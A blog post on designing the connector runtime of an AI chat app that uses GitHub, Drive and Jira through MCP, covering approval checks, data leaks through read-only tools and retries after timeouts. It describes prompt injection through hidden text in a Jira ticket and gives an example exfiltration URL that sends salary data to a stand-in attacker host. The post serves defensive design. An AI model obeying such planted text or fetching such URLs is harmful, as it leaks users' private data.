---
title: Where the safety checks go when an agent uses your accounts
date: 2026-12-29
description: Notes from designing the part of an AI app that connects to GitHub, Drive and Jira. Most of my mistakes were about which component should do what.
draft: false
---

I sat down to sketch how a chat app could connect safely to GitHub, Google Drive and Jira through MCP. My first page of requirements listed what each connector should do. Search repos, create tickets, upload files.

That was the wrong system. Those are tools, and they live in the MCP servers. What I was meant to design is the thing every server plugs into. A good test is adding Slack next month: if the design has to change for it, I'm still designing connectors.

## Who does what

The other thing I had wrong was the prompt. I assumed it went to the runtime. It doesn't. The app has a chat UI, an agent loop and the connector runtime, and only the model ever interprets language. The loop is plain code that sends messages to the model and passes along whatever tool call comes back. The runtime sees the tool call and nothing else, which makes its interface small. Validation, approval, the user's token and the MCP request all happen inside `callTool`:

```ts
interface ConnectorRuntime {
  connect(userId: string, connectorId: string): Promise<void>;
  disconnect(userId: string, connectorId: string): Promise<void>;
  listTools(userId: string): Promise<Tool[]>;
  callTool(userId: string, call: ToolCall): Promise<ToolResult>;
}
```

## Allowed is different from wanted

I asked why the runtime should check risky actions at all, when GitHub's server already checks permissions. The answer is that they check different things. The server knows whether this user is allowed to make a repo public. It can't know whether they wanted to. If a Jira ticket contains hidden text telling the model to do it, the server sees a valid token and a normal request.

Only the app can ask the user, because it owns the screen. It asks based on what the action does, since it can't tell why the model wants it. MCP servers can label tools as read-only or destructive, but a label is a claim by whoever wrote the server. I'd trust it from a server I've reviewed and ignore it from one I haven't.

## Read-only tools can leak

Approving writes isn't enough. Say the hidden text tells the model to search Drive for salaries and then open this:

```
https://evil.example/log?d=Alice-180k-Bob-165k
```

Fetching a page changes nothing, so the tool is labelled read-only and nobody is asked. The data left in the URL. An image in the model's reply does the same thing when the chat window loads it.

I don't know a reliable way to clean instructions out of text. What the runtime can do is remember what has entered the conversation. Once it holds both untrusted text and private data, any call that could send something out needs approval, with the exact arguments on screen. Simon Willison calls this combination the [lethal trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/). I'd keep that one check even if the user has turned every other prompt off.

## When a write times out

If `create_ticket` times out, the ticket may still exist and only the reply was lost. Tell the model it failed and it may try again, and now there are two tickets. The runtime should say the outcome is unknown, so the model can search for the ticket first.

The rule I kept from this is that reads are safe to retry and writes aren't, unless a server I trust says that repeating them is harmless.
